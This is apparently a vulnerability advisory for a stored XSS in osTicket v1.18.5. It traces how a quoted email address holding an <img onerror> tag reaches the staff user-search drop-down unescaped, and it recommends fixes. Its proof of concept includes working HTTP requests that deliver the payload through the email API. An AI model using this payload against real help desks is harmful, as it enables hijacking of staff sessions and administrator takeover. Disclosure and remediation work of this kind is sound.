# osTicket Stored XSS via Quoted Email Address in User Autocomplete

## Summary

When processing inbound email recipients, osTicket v1.18.5 validates addresses with PEAR `Mail_RFC822` and accepts a quoted local-part, which can contain HTML tags such as `<img ...>`; the address is then written to the database as-is. The staff-side user search endpoint `UsersAjaxAPI::search()` escapes only `name`, not `email`, and concatenates it into the returned `info` field; the front-end `bootstrap-typeahead` renders `info` with `.html()`, which executes arbitrary JavaScript in the staff/admin browser session (for example, an `alert(document.domain)` pop-up).

After sending a crafted email to the help desk, the attacker only has to wait for a staff member to type a search term in the SCP user search box that matches the email domain; the XSS fires as soon as the search result drop-down renders, allowing the CSRF token to be stolen and the account to be taken over.

## Details

- Affected version: osTicket v1.18.5 (commit `c0cb19a46003b4891ee56e54bb01b0ae83a2938d`)
- Vulnerable components:
  - `include/class.mailparse.php` `EmailDataParser::getHeaderInfo()`: builds `$email = strtolower($addr->mailbox).'@'.$addr->host` from To/Cc addresses without HTML encoding or character filtering
  - `include/class.validator.php` `Validator::is_email()` (lines 166-190): calls PEAR `Mail_RFC822::parseAddressList()` directly and only checks that `mailbox` is non-empty and `host` is not `localhost`; an RFC 822 quoted local-part such as `"<img ...>"@evil.test` passes validation
  - `include/class.user.php` `User::fromVars()` (lines 220-241): once `Validator::is_email($vars['email'])` passes, `UserEmail::ensure($vars['email'])` writes the raw address string into `ost_user_email.address`
  - `include/ajax.users.php` `UsersAjaxAPI::search()` (lines 98-111): `$name` is passed through `Format::htmlchars()` but `$email` is not escaped, and both are concatenated directly into `'info'=>"$email - $name"` in the JSON response
  - `include/staff/users.inc.php` lines 241-251: initializes the typeahead for the user search box `#basic-user-search`, with `ajax.php/users/local` as the data source and `/bin/true` as the `property`
  - `js/bootstrap-typeahead.js` line 343 defaults to `render: 'info'`; lines 165-179 `render()` ultimately calls `i.find('a').html(that.highlighter(item, orig))`, inserting `info` into the DOM as HTML

Attack chain: crafted email `To` address → `EmailDataParser::getHeaderInfo()` → `Ticket::postMessage()` → `User::fromVars()` stores the raw email address containing `<img>` → a staff member searches for users → `ajax.php/users/local` returns the raw HTML in the JSON `info` field → `bootstrap-typeahead` renders it with `.html()` → `<img onerror=...>` executes JavaScript in the staff session.

Preconditions:
- The attacker can send email to the help desk address (`support@example.com` is the system default incoming email)
- A staff member uses the SCP user search box and types at least 3 characters that match the malicious email address (e.g. `evil.test`)
- The server lowercases email addresses, so the payload must be lowercase; the search term must match the email domain and must not appear inside the `onerror` JavaScript string (e.g. `evil.test`) — do not type a term that overlaps the script (e.g. `alert`), otherwise the highlighter inserts `<strong>` into the `onerror` value and causes a syntax error

## Proof of Concept

Test environment: Ubuntu 24.04 + nginx + PHP 8.4.28 + MariaDB 10.11.14, osTicket v1.18.5 deployed at `http://192.168.127.134:8088`.

Setup:
- API key `OSTESTKEY0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ` configured, with `ost_api_key.ipaddr` set to `192.168.127.1` (matching the request source IP)
- `support@example.com` is the system default incoming email address

Step 1: Deliver an email whose `To` address has a malicious quoted local-part through the email API:

```http
POST /api/http.php/tickets.email HTTP/1.1
Host: 192.168.127.134:8088
X-API-Key: OSTESTKEY0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZ
Content-Type: message/rfc822
Content-Length: 304

From: Reporter2 <reporter2@other.test>
To: "<img src=x onerror=alert(document.domain)>"@evil.test, support@example.com
Subject: R2 alert repro
Message-ID: <r2-alert-final@other.test>
Date: Wed, 30 Dec 2026 11:25:00 +0000
MIME-Version: 1.0
Content-Type: text/plain; charset=UTF-8

hello r2 alert
```

Expected result: `201 Created` with ticket number `249125`; a new row is added to `ost_user_email` with `user_id=15` and `address="<img src=x onerror=alert(document.domain)>"@evil.test`.

Step 2: The staff session requests the user search endpoint:

```http
GET /scp/ajax.php/users/local?q=evil.test HTTP/1.1
Host: 192.168.127.134:8088
Cookie: OSTSESSID=<logged-in staff session cookie>
Accept: */*
```

The `email` and `info` fields of the returned JSON contain the unescaped `<img>` tag:

```json
[{"email":"\"<img src=x onerror=alert(document.domain)>\"@evil.test","name":"&quot;&lt;img src=&quot;x&quot; alt=&quot;image&quot; \/&gt;&quot;","info":"\"<img src=x onerror=alert(document.domain)>\"@evil.test - &quot;&lt;img src=&quot;x&quot; alt=&quot;image&quot; \/&gt;&quot;","id":15,"\/bin\/true":"evil.test"}]
```

Step 3: A staff member types `evil.test` into the `#basic-user-search` box on the SCP user list page (`/scp/users.php`). The typeahead drop-down renders the `info` field, the `onerror` of the `<img>` fires, and the browser displays an `alert` dialog containing `document.domain` (`192.168.127.134`), proving that JavaScript executed in the staff session.

## Impact

- An unauthenticated attacker can store a malicious email address containing HTML through an inbound email; when any staff member or administrator types a search term matching that address in the SCP user search box, arbitrary JavaScript executes in their browser session
- The attacker can read the CSRF token (`meta[name=csrf_token]`) and call backend endpoints as the current staff member (create administrator accounts, change system configuration, export or delete data)
- Commit `f334746` in v1.18.5 only added `Format::htmlchars()` to email output in templates; it does not cover the `info` field returned by the AJAX user search endpoint, and HTML characters in quoted local-parts are still accepted
- Recommended fix:
  - Apply `Format::htmlchars()` to the whole `info` field in `UsersAjaxAPI::search()` before returning it, or switch the front-end typeahead to `.text()` rendering
  - Make `Validator::is_email()` reject quoted local-parts containing HTML special characters such as `<`, `>` and quotes, or normalize email addresses consistently
  - Apply output encoding consistently to every AJAX search endpoint whose response is rendered as HTML on the front end
